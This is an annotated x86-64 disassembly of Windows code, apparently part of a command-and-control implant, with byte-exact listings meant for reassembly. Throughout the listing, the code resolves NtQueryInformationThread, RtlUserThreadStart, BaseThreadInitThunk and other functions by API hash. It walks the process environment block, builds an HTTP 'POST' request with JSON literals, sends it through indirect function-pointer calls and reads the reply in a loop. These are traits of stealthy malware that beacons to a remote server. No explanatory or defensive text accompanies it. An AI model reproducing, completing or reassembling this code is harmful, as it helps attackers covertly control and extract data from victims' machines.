000016b7: 48 c7 84 24 c8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc8], 0
000016c3: e8 e8 fb ff ff             call 0x12b0
000016c8: 48 89 f2                   mov rdx, rsi
000016cb: 41 b8 08 00 00 00          mov r8d, 8
000016d1: 48 89 c1                   mov rcx, rax
000016d4: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
000016dc: e8 ef 1e 00 00             call 0x35d0
000016e1: 48 8b 84 24 c8 00 00 00    mov rax, qword ptr [rsp + 0xc8]
000016e9: 4d 89 f0                   mov r8, r14
000016ec: 4c 89 ea                   mov rdx, r13
000016ef: 48 8d 4c 07 08             lea rcx, [rdi + rax + 8]
000016f4: e8 d7 1e 00 00             call 0x35d0
000016f9: 48 8b 4d 18                mov rcx, qword ptr [rbp + 0x18]
000016fd: 48 8d 94 24 b0 00 00 00    lea rdx, [rsp + 0xb0]
00001705: e8 2e ea ff ff             call 0x138
0000170a: 4c 8b 84 24 c8 00 00 00    mov r8, qword ptr [rsp + 0xc8]
00001712: 31 d2                      xor edx, edx
00001714: 49 89 c4                   mov r12, rax
00001717: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001720: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001724: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001728: ff 93 20 01 00 00          call qword ptr [rbx + 0x120]
0000172e: e9 00 ff ff ff             jmp 0x1633
00001733: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001738: 4c 8b 83 d8 00 00 00       mov r8, qword ptr [rbx + 0xd8]
0000173f: ba dd ee 61 bc             mov edx, 0xbc61eedd   ; API hash 0xbc61eedd -> NtQueryInformationThread
00001744: 48 89 d9                   mov rcx, rbx
00001747: e8 c4 ee ff ff             call 0x610
0000174c: 31 d2                      xor edx, edx
0000174e: 41 b8 01 00 00 00          mov r8d, 1
00001754: 48 89 83 b0 01 00 00       mov qword ptr [rbx + 0x1b0], rax
0000175b: 48 89 c1                   mov rcx, rax
0000175e: e8 6d f6 ff ff             call 0xdd0
00001763: 48 8b 8b b0 01 00 00       mov rcx, qword ptr [rbx + 0x1b0]
0000176a: 66 89 83 b8 01 00 00       mov word ptr [rbx + 0x1b8], ax
00001771: e8 7a f3 ff ff             call 0xaf0
00001776: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
0000177e: 4d 89 e1                   mov r9, r12
00001781: 41 b8 09 00 00 00          mov r8d, 9
00001787: 48 89 83 c0 01 00 00       mov qword ptr [rbx + 0x1c0], rax
0000178e: 48 c7 c2 fe ff ff ff       mov rdx, 0xfffffffffffffffe
00001795: 48 89 d9                   mov rcx, rbx
00001798: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
000017a1: e8 5a 25 00 00             call 0x3d00
000017a6: 85 c0                      test eax, eax
000017a8: 0f 85 ae fc ff ff          jne 0x145c
000017ae: 48 8b 8b c8 01 00 00       mov rcx, qword ptr [rbx + 0x1c8]
000017b5: 48 85 c9                   test rcx, rcx
000017b8: 0f 84 9e fc ff ff          je 0x145c
000017be: 48 b8 ff ff ff ff ef 7f 00 00 movabs rax, 0x7fefffffffff
000017c8: 48 39 c1                   cmp rcx, rax
000017cb: 0f 8e 7e 00 00 00          jle 0x184f   ; GAS-encoding override (exact bytes)
000017d1: e8 9a f2 ff ff             call 0xa70
000017d6: 48 89 83 c8 01 00 00       mov qword ptr [rbx + 0x1c8], rax
000017dd: e9 7a fc ff ff             jmp 0x145c
000017e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000017e8: 4c 8b 83 d8 00 00 00       mov r8, qword ptr [rbx + 0xd8]
000017ef: ba ad db 03 44             mov edx, 0x4403dbad   ; API hash 0x4403dbad -> RtlUserThreadStart
000017f4: 48 89 d9                   mov rcx, rbx
000017f7: e8 14 ee ff ff             call 0x610
000017fc: 48 89 83 68 01 00 00       mov qword ptr [rbx + 0x168], rax
00001803: 48 89 c1                   mov rcx, rax
00001806: e8 65 f2 ff ff             call 0xa70
0000180b: 48 83 bb 70 01 00 00 00    cmp qword ptr [rbx + 0x170], 0
00001813: 48 89 83 68 01 00 00       mov qword ptr [rbx + 0x168], rax
0000181a: 0f 85 27 fc ff ff          jne 0x1447
00001820: 4c 8b 83 e0 00 00 00       mov r8, qword ptr [rbx + 0xe0]
00001827: ba 6a 5c ad 97             mov edx, 0x97ad5c6a   ; API hash 0x97ad5c6a -> BaseThreadInitThunk
0000182c: 48 89 d9                   mov rcx, rbx
0000182f: e8 dc ed ff ff             call 0x610
00001834: 48 89 83 70 01 00 00       mov qword ptr [rbx + 0x170], rax
0000183b: 48 89 c1                   mov rcx, rax
0000183e: e8 2d f2 ff ff             call 0xa70
00001843: 48 89 83 70 01 00 00       mov qword ptr [rbx + 0x170], rax
0000184a: e9 f8 fb ff ff             jmp 0x1447
0000184f: 4c 8b 83 d8 00 00 00       mov r8, qword ptr [rbx + 0xd8]
00001856: 48 89 d9                   mov rcx, rbx
00001859: ba d8 8a 7f 7d             mov edx, 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
0000185e: e8 ad ed ff ff             call 0x610
00001863: 48 89 83 c8 01 00 00       mov qword ptr [rbx + 0x1c8], rax
0000186a: 48 89 c1                   mov rcx, rax
0000186d: e9 5f ff ff ff             jmp 0x17d1
00001872: 90                         nop
00001873: 90                         nop
00001874: 90                         nop
00001875: 90                         nop
00001876: 90                         nop
00001877: 90                         nop
00001878: 90                         nop
00001879: 90                         nop
0000187a: 90                         nop
0000187b: 90                         nop
0000187c: 90                         nop
0000187d: 90                         nop
0000187e: 90                         nop
0000187f: 90                         nop
00001880: 55                         push rbp
00001881: 41 b9 22 7d 00 00          mov r9d, 0x7d22
00001887: 48 b8 7b 22 33 22 3a 31 2c 22 movabs rax, 0x222c313a2233227b   ; literal "{"3":1,""
00001891: 48 89 e5                   mov rbp, rsp
00001894: 41 57                      push r15
00001896: 41 56                      push r14
00001898: 49 89 ce                   mov r14, rcx
0000189b: 41 55                      push r13
0000189d: 41 54                      push r12
0000189f: 57                         push rdi
000018a0: 56                         push rsi
000018a1: 53                         push rbx
000018a2: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000018a6: 48 81 ec 10 01 00 00       sub rsp, 0x110
000018ad: 4c 8d ac 24 a3 00 00 00    lea r13, [rsp + 0xa3]
000018b5: 66 44 89 4c 24 71          mov word ptr [rsp + 0x71], r9w
000018bb: 4c 8d 64 24 71             lea r12, [rsp + 0x71]
000018c0: 4c 89 e9                   mov rcx, r13
000018c3: c6 84 24 87 00 00 00 00    mov byte ptr [rsp + 0x87], 0
000018cb: c7 84 24 83 00 00 00 50 4f 53 54 mov dword ptr [rsp + 0x83], 0x54534f50   ; literal "POST"
000018d6: 48 89 84 24 a3 00 00 00    mov qword ptr [rsp + 0xa3], rax
000018de: c7 84 24 ab 00 00 00 30 22 3a 22 mov dword ptr [rsp + 0xab], 0x223a2230   ; literal "0":""
000018e9: c6 84 24 af 00 00 00 00    mov byte ptr [rsp + 0xaf], 0
000018f1: c6 44 24 73 00             mov byte ptr [rsp + 0x73], 0
000018f6: c7 44 24 74 00 00 00 00    mov dword ptr [rsp + 0x74], 0
000018fe: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
0000190a: 48 c7 84 24 90 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x90], 0
00001916: c7 44 24 78 00 11 00 00    mov dword ptr [rsp + 0x78], 0x1100
0000191e: e8 8d 1d 00 00             call 0x36b0
00001923: 49 8b 8e b0 00 00 00       mov rcx, qword ptr [r14 + 0xb0]
0000192a: 48 89 c3                   mov rbx, rax
0000192d: e8 7e 1d 00 00             call 0x36b0
00001932: 4c 89 e1                   mov rcx, r12
00001935: 01 c3                      add ebx, eax
00001937: e8 74 1d 00 00             call 0x36b0
0000193c: ba 08 00 00 00             mov edx, 8
00001941: 01 c3                      add ebx, eax
00001943: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000194c: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001950: 8d 73 01                   lea esi, [rbx + 1]
00001953: 49 89 f0                   mov r8, rsi
00001956: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000195a: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
00001961: 4c 89 ea                   mov rdx, r13
00001964: 48 89 c1                   mov rcx, rax
00001967: 49 89 c7                   mov r15, rax
0000196a: e8 a1 1c 00 00             call 0x3610
0000196f: 49 8b 96 b0 00 00 00       mov rdx, qword ptr [r14 + 0xb0]
00001976: 4c 89 f9                   mov rcx, r15
00001979: e8 92 1c 00 00             call 0x3610
0000197e: 4c 89 e2                   mov rdx, r12
00001981: 4c 89 f9                   mov rcx, r15
00001984: e8 87 1c 00 00             call 0x3610
00001989: 49 89 f0                   mov r8, rsi
0000198c: ba 08 00 00 00             mov edx, 8
00001991: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000199a: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000199e: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000019a2: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
000019a9: 41 89 d8                   mov r8d, ebx
000019ac: 4c 89 f9                   mov rcx, r15
000019af: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
000019b7: 4d 8b 8e c0 00 00 00       mov r9, qword ptr [r14 + 0xc0]
000019be: 48 89 c2                   mov rdx, rax
000019c1: 48 89 44 24 58             mov qword ptr [rsp + 0x58], rax
000019c6: e8 e5 e7 ff ff             call 0x1b0
000019cb: 41 8b 86 ac 00 00 00       mov eax, dword ptr [r14 + 0xac]
000019d2: 85 c0                      test eax, eax
000019d4: 0f 84 56 09 00 00          je 0x2330
000019da: 83 f8 01                   cmp eax, 1
000019dd: 0f 84 35 0a 00 00          je 0x2418
000019e3: 83 f8 02                   cmp eax, 2
000019e6: 0f 84 94 09 00 00          je 0x2380
000019ec: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
000019f4: 48 8d b4 24 b0 00 00 00    lea rsi, [rsp + 0xb0]
000019fc: e8 af 1c 00 00             call 0x36b0
00001a01: 49 8b 4e 78                mov rcx, qword ptr [r14 + 0x78]
00001a05: 48 89 c3                   mov rbx, rax
00001a08: e8 a3 1c 00 00             call 0x36b0
00001a0d: 49 8b 8e 80 00 00 00       mov rcx, qword ptr [r14 + 0x80]
00001a14: 01 c3                      add ebx, eax
00001a16: e8 95 1c 00 00             call 0x36b0
00001a1b: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
00001a24: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
00001a28: 44 8d 44 03 01             lea r8d, [rbx + rax + 1]
00001a2d: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
00001a31: ba 08 00 00 00             mov edx, 8
00001a36: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
00001a3d: 49 8b 56 78                mov rdx, qword ptr [r14 + 0x78]
00001a41: 48 89 c1                   mov rcx, rax
00001a44: 48 89 c7                   mov rdi, rax
00001a47: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00001a4c: e8 bf 1b 00 00             call 0x3610
00001a51: 48 8b 94 24 90 00 00 00    mov rdx, qword ptr [rsp + 0x90]
00001a59: 48 89 f9                   mov rcx, rdi
00001a5c: e8 af 1b 00 00             call 0x3610
00001a61: 49 8b 96 80 00 00 00       mov rdx, qword ptr [r14 + 0x80]
00001a68: 48 89 f9                   mov rcx, rdi
00001a6b: 48 8d 7c 24 74             lea rdi, [rsp + 0x74]
00001a70: e8 9b 1b 00 00             call 0x3610
00001a75: 49 8b 56 60                mov rdx, qword ptr [r14 + 0x60]
00001a79: 49 8b 8e d0 01 00 00       mov rcx, qword ptr [r14 + 0x1d0]
00001a80: 49 89 f8                   mov r8, rdi
00001a83: 48 c7 84 24 b8 00 00 00 05 00 00 00 mov qword ptr [rsp + 0xb8], 5
00001a8f: 48 83 fa 01                cmp rdx, 1
00001a93: 48 89 8c 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rcx
00001a9b: 49 8b 8e b8 00 00 00       mov rcx, qword ptr [r14 + 0xb8]
00001aa2: 48 19 c0                   sbb rax, rax
00001aa5: 48 89 94 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rdx
00001aad: 48 f7 d0                   not rax
00001ab0: 48 89 8c 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rcx
00001ab8: 4c 89 f1                   mov rcx, r14
00001abb: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00001ac7: 83 e0 03                   and eax, 3
00001aca: 48 83 fa 01                cmp rdx, 1
00001ace: 48 89 f2                   mov rdx, rsi
00001ad1: 45 19 e4                   sbb r12d, r12d
00001ad4: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
00001adc: 48 c7 84 24 e0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe0], 0
00001ae8: 41 f7 d4                   not r12d
00001aeb: 41 83 e4 03                and r12d, 3
00001aef: 41 83 be a8 00 00 00 01    cmp dword ptr [r14 + 0xa8], 1
00001af7: 19 db                      sbb ebx, ebx
00001af9: e8 c2 f8 ff ff             call 0x13c0
00001afe: 44 8b 44 24 74             mov r8d, dword ptr [rsp + 0x74]
00001b03: 81 e3 00 00 80 ff          and ebx, 0xff800000
00001b09: 81 eb 00 fd 37 7b          sub ebx, 0x7b37fd00
00001b0f: 45 85 c0                   test r8d, r8d
00001b12: 75 20                      jne 0x1b34
00001b14: c7 44 24 20 00 00 00 00    mov dword ptr [rsp + 0x20], 0
00001b1c: 49 8b 8e b8 00 00 00       mov rcx, qword ptr [r14 + 0xb8]
00001b23: 45 31 c9                   xor r9d, r9d
00001b26: 44 89 e2                   mov edx, r12d
00001b29: 4d 8b 46 60                mov r8, qword ptr [r14 + 0x60]
00001b2d: 41 ff 96 d0 01 00 00       call qword ptr [r14 + 0x1d0]
00001b34: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00001b39: 48 8b 54 24 68             mov rdx, qword ptr [rsp + 0x68]
00001b3e: 48 85 d2                   test rdx, rdx
00001b41: 0f 84 52 07 00 00          je 0x2299
00001b47: 49 8b 86 d8 01 00 00       mov rax, qword ptr [r14 + 0x1d8]
00001b4e: 48 89 94 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rdx
00001b56: 4c 89 f1                   mov rcx, r14
00001b59: 49 89 f8                   mov r8, rdi
00001b5c: 48 c7 84 24 b8 00 00 00 08 00 00 00 mov qword ptr [rsp + 0xb8], 8
00001b68: 48 89 f2                   mov rdx, rsi
00001b6b: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001b73: 49 8b 06                   mov rax, qword ptr [r14]
00001b76: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00001b82: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
00001b8a: 41 8b 86 a4 00 00 00       mov eax, dword ptr [r14 + 0xa4]
00001b91: 48 c7 84 24 e0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe0], 0
00001b9d: 48 89 84 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rax
00001ba5: 48 c7 84 24 e8 00 00 00 03 00 00 00 mov qword ptr [rsp + 0xe8], 3
00001bb1: 48 c7 84 24 f0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xf0], 0
00001bbd: 48 c7 84 24 f8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xf8], 0
00001bc9: e8 f2 f7 ff ff             call 0x13c0
00001bce: 8b 4c 24 74                mov ecx, dword ptr [rsp + 0x74]
00001bd2: 85 c9                      test ecx, ecx
00001bd4: 75 3c                      jne 0x1c12
00001bd6: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00001bdf: 49 8b 16                   mov rdx, qword ptr [r14]
00001be2: 45 31 c9                   xor r9d, r9d
00001be5: c7 44 24 30 00 00 00 00    mov dword ptr [rsp + 0x30], 0
00001bed: 45 0f b7 86 a4 00 00 00    movzx r8d, word ptr [r14 + 0xa4]
00001bf5: c7 44 24 28 03 00 00 00    mov dword ptr [rsp + 0x28], 3
00001bfd: 48 8b 4c 24 68             mov rcx, qword ptr [rsp + 0x68]
00001c02: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001c0b: 41 ff 96 d8 01 00 00       call qword ptr [r14 + 0x1d8]
00001c12: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
00001c17: 48 8b 54 24 48             mov rdx, qword ptr [rsp + 0x48]
00001c1c: 48 85 d2                   test rdx, rdx
00001c1f: 0f 84 68 06 00 00          je 0x228d
00001c25: 49 8b 86 e0 01 00 00       mov rax, qword ptr [r14 + 0x1e0]
00001c2c: 48 89 94 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rdx
00001c34: 49 89 f8                   mov r8, rdi
00001c37: 48 89 f2                   mov rdx, rsi
00001c3a: 4c 8d ac 24 83 00 00 00    lea r13, [rsp + 0x83]
00001c42: 4c 89 f1                   mov rcx, r14
00001c45: 48 c7 84 24 b8 00 00 00 08 00 00 00 mov qword ptr [rsp + 0xb8], 8
00001c51: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001c59: 49 8b 46 08                mov rax, qword ptr [r14 + 8]
00001c5d: 4c 89 ac 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], r13
00001c65: 48 89 84 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rax
00001c6d: 89 d8                      mov eax, ebx
00001c6f: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00001c7b: 48 c7 84 24 e0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe0], 0
00001c87: 48 c7 84 24 e8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe8], 0
00001c93: 48 89 84 24 f0 00 00 00    mov qword ptr [rsp + 0xf0], rax
00001c9b: 48 c7 84 24 f8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xf8], 0
00001ca7: e8 14 f7 ff ff             call 0x13c0
00001cac: 8b 54 24 74                mov edx, dword ptr [rsp + 0x74]
00001cb0: 85 d2                      test edx, edx
00001cb2: 75 35                      jne 0x1ce9
00001cb4: 89 5c 24 30                mov dword ptr [rsp + 0x30], ebx
00001cb8: 4d 8b 46 08                mov r8, qword ptr [r14 + 8]
00001cbc: 45 31 c9                   xor r9d, r9d
00001cbf: 4c 89 ea                   mov rdx, r13
00001cc2: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00001ccb: 48 8b 4c 24 48             mov rcx, qword ptr [rsp + 0x48]
00001cd0: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00001cd9: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001ce2: 41 ff 96 e0 01 00 00       call qword ptr [r14 + 0x1e0]
00001ce9: 49 89 c4                   mov r12, rax
00001cec: 48 85 c0                   test rax, rax
00001cef: 0f 84 8c 05 00 00          je 0x2281
00001cf5: 49 8b 4e 68                mov rcx, qword ptr [r14 + 0x68]
00001cf9: 49 8b 86 e8 01 00 00       mov rax, qword ptr [r14 + 0x1e8]
00001d00: 48 85 c9                   test rcx, rcx
00001d03: 0f 84 d5 00 00 00          je 0x1dde
00001d09: 49 83 7e 70 00             cmp qword ptr [r14 + 0x70], 0
00001d0e: 0f 84 ca 00 00 00          je 0x1dde
00001d14: 48 89 8c 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rcx
00001d1c: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001d24: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
00001d30: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001d38: 48 c7 84 24 c8 00 00 00 2b 00 00 00 mov qword ptr [rsp + 0xc8], 0x2b
00001d44: e8 67 19 00 00             call 0x36b0
00001d49: 49 89 f8                   mov r8, rdi
00001d4c: 48 89 f2                   mov rdx, rsi
00001d4f: 4c 89 f1                   mov rcx, r14
00001d52: 48 83 c0 01                add rax, 1
00001d56: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
00001d5e: e8 5d f6 ff ff             call 0x13c0
00001d63: 44 8b 6c 24 74             mov r13d, dword ptr [rsp + 0x74]
00001d68: 45 85 ed                   test r13d, r13d
00001d6b: 0f 84 bf 07 00 00          je 0x2530
00001d71: 49 8b 4e 70                mov rcx, qword ptr [r14 + 0x70]
00001d75: 49 8b 86 e8 01 00 00       mov rax, qword ptr [r14 + 0x1e8]
00001d7c: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
00001d88: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001d90: 48 89 8c 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rcx
00001d98: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001da0: 48 c7 84 24 c8 00 00 00 2c 00 00 00 mov qword ptr [rsp + 0xc8], 0x2c
00001dac: e8 ff 18 00 00             call 0x36b0
00001db1: 49 89 f8                   mov r8, rdi
00001db4: 48 89 f2                   mov rdx, rsi
00001db7: 4c 89 f1                   mov rcx, r14
00001dba: 48 83 c0 01                add rax, 1
00001dbe: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
00001dc6: e8 f5 f5 ff ff             call 0x13c0
00001dcb: 8b 5c 24 74                mov ebx, dword ptr [rsp + 0x74]
00001dcf: 85 db                      test ebx, ebx
00001dd1: 0f 84 29 07 00 00          je 0x2500
00001dd7: 49 8b 86 e8 01 00 00       mov rax, qword ptr [r14 + 0x1e8]
00001dde: 48 8d 5c 24 78             lea rbx, [rsp + 0x78]
00001de3: 49 89 f8                   mov r8, rdi
00001de6: 48 89 f2                   mov rdx, rsi
00001de9: 4c 89 f1                   mov rcx, r14
00001dec: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001df4: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
00001e00: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001e08: 48 c7 84 24 c8 00 00 00 1f 00 00 00 mov qword ptr [rsp + 0xc8], 0x1f
00001e14: 48 89 9c 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rbx
00001e1c: 48 c7 84 24 d8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xd8], 4
00001e28: e8 93 f5 ff ff             call 0x13c0
00001e2d: 44 8b 5c 24 74             mov r11d, dword ptr [rsp + 0x74]
00001e32: 45 85 db                   test r11d, r11d
00001e35: 0f 84 25 05 00 00          je 0x2360
00001e3b: 45 8b 96 a0 00 00 00       mov r10d, dword ptr [r14 + 0xa0]
00001e42: 31 db                      xor ebx, ebx
00001e44: 45 85 d2                   test r10d, r10d
00001e47: 0f 8e 8f 00 00 00          jle 0x1edc
00001e4d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001e50: 49 8b 86 f0 01 00 00       mov rax, qword ptr [r14 + 0x1f0]
00001e57: 49 89 f8                   mov r8, rdi
00001e5a: 48 89 f2                   mov rdx, rsi
00001e5d: 4c 89 f1                   mov rcx, r14
00001e60: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
00001e6c: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001e74: 49 8b 44 de 10             mov rax, qword ptr [r14 + rbx*8 + 0x10]
00001e79: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001e81: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
00001e89: 48 c7 84 24 d0 00 00 00 ff ff ff ff mov qword ptr [rsp + 0xd0], 0xffffffffffffffff
00001e95: 48 c7 84 24 d8 00 00 00 00 00 00 20 mov qword ptr [rsp + 0xd8], 0x20000000
00001ea1: e8 1a f5 ff ff             call 0x13c0
00001ea6: 44 8b 44 24 74             mov r8d, dword ptr [rsp + 0x74]
00001eab: 45 85 c0                   test r8d, r8d
00001eae: 75 1b                      jne 0x1ecb
00001eb0: 49 8b 54 de 10             mov rdx, qword ptr [r14 + rbx*8 + 0x10]
00001eb5: 41 b9 00 00 00 20          mov r9d, 0x20000000
00001ebb: 41 b8 ff ff ff ff          mov r8d, 0xffffffff
00001ec1: 4c 89 e1                   mov rcx, r12
00001ec4: 41 ff 96 f0 01 00 00       call qword ptr [r14 + 0x1f0]
00001ecb: 48 83 c3 01                add rbx, 1
00001ecf: 41 39 9e a0 00 00 00       cmp dword ptr [r14 + 0xa0], ebx
00001ed6: 0f 8f 74 ff ff ff          jg 0x1e50
00001edc: 49 8b 86 f8 01 00 00       mov rax, qword ptr [r14 + 0x1f8]
00001ee3: 48 c7 84 24 b8 00 00 00 05 00 00 00 mov qword ptr [rsp + 0xb8], 5
00001eef: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001ef7: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001eff: 48 8b 44 24 50             mov rax, qword ptr [rsp + 0x50]
00001f04: 48 c7 84 24 c8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc8], 0
00001f10: 48 89 c1                   mov rcx, rax
00001f13: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
00001f1b: 48 c7 84 24 d0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd0], 0
00001f27: e8 84 17 00 00             call 0x36b0
00001f2c: 49 89 f8                   mov r8, rdi
00001f2f: 48 89 f2                   mov rdx, rsi
00001f32: 4c 89 f1                   mov rcx, r14
00001f35: 48 89 84 24 e0 00 00 00    mov qword ptr [rsp + 0xe0], rax
00001f3d: e8 7e f4 ff ff             call 0x13c0
00001f42: 44 8b 4c 24 74             mov r9d, dword ptr [rsp + 0x74]
00001f47: 45 85 c9                   test r9d, r9d
00001f4a: 0f 84 f8 04 00 00          je 0x2448
00001f50: 85 c0                      test eax, eax
00001f52: 0f 84 1f 03 00 00          je 0x2277
00001f58: 48 8d 44 24 7c             lea rax, [rsp + 0x7c]
00001f5d: 48 8d 9c 24 98 00 00 00    lea rbx, [rsp + 0x98]
00001f65: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00001f6a: 45 31 ed                   xor r13d, r13d
00001f6d: 48 89 5c 24 60             mov qword ptr [rsp + 0x60], rbx
00001f72: 49 89 c7                   mov r15, rax
00001f75: eb 6b                      jmp 0x1fe2
00001f77: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001f80: 44 8d 48 01                lea r9d, [rax + 1]
00001f84: ba 08 00 00 00             mov edx, 8
00001f89: 41 ff 96 18 01 00 00       call qword ptr [r14 + 0x118]
00001f90: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00001f98: 44 8b 84 24 98 00 00 00    mov r8d, dword ptr [rsp + 0x98]
00001fa0: 44 89 e9                   mov ecx, r13d
00001fa3: 48 89 da                   mov rdx, rbx
00001fa6: 48 01 c1                   add rcx, rax
00001fa9: e8 22 16 00 00             call 0x35d0
00001fae: 31 d2                      xor edx, edx
00001fb0: 49 89 d8                   mov r8, rbx
00001fb3: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001fbc: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001fc0: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001fc4: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00001fcb: 44 03 ac 24 98 00 00 00    add r13d, dword ptr [rsp + 0x98]
00001fd3: 48 8b 94 24 88 00 00 00    mov rdx, qword ptr [rsp + 0x88]
00001fdb: 44 89 e8                   mov eax, r13d
00001fde: c6 04 02 00                mov byte ptr [rdx + rax], 0
00001fe2: 49 8b 86 00 02 00 00       mov rax, qword ptr [r14 + 0x200]
00001fe9: 4c 89 f1                   mov rcx, r14
00001fec: 49 89 f8                   mov r8, rdi
00001fef: 48 89 f2                   mov rdx, rsi
00001ff2: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00001ffa: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00002002: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
0000200e: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00002016: 4c 89 bc 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], r15
0000201e: 48 c7 84 24 d0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd0], 0
0000202a: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00002036: e8 85 f3 ff ff             call 0x13c0
0000203b: 8b 4c 24 74                mov ecx, dword ptr [rsp + 0x74]
0000203f: 85 c9                      test ecx, ecx
00002041: 75 13                      jne 0x2056
00002043: 45 31 c9                   xor r9d, r9d
00002046: 45 31 c0                   xor r8d, r8d
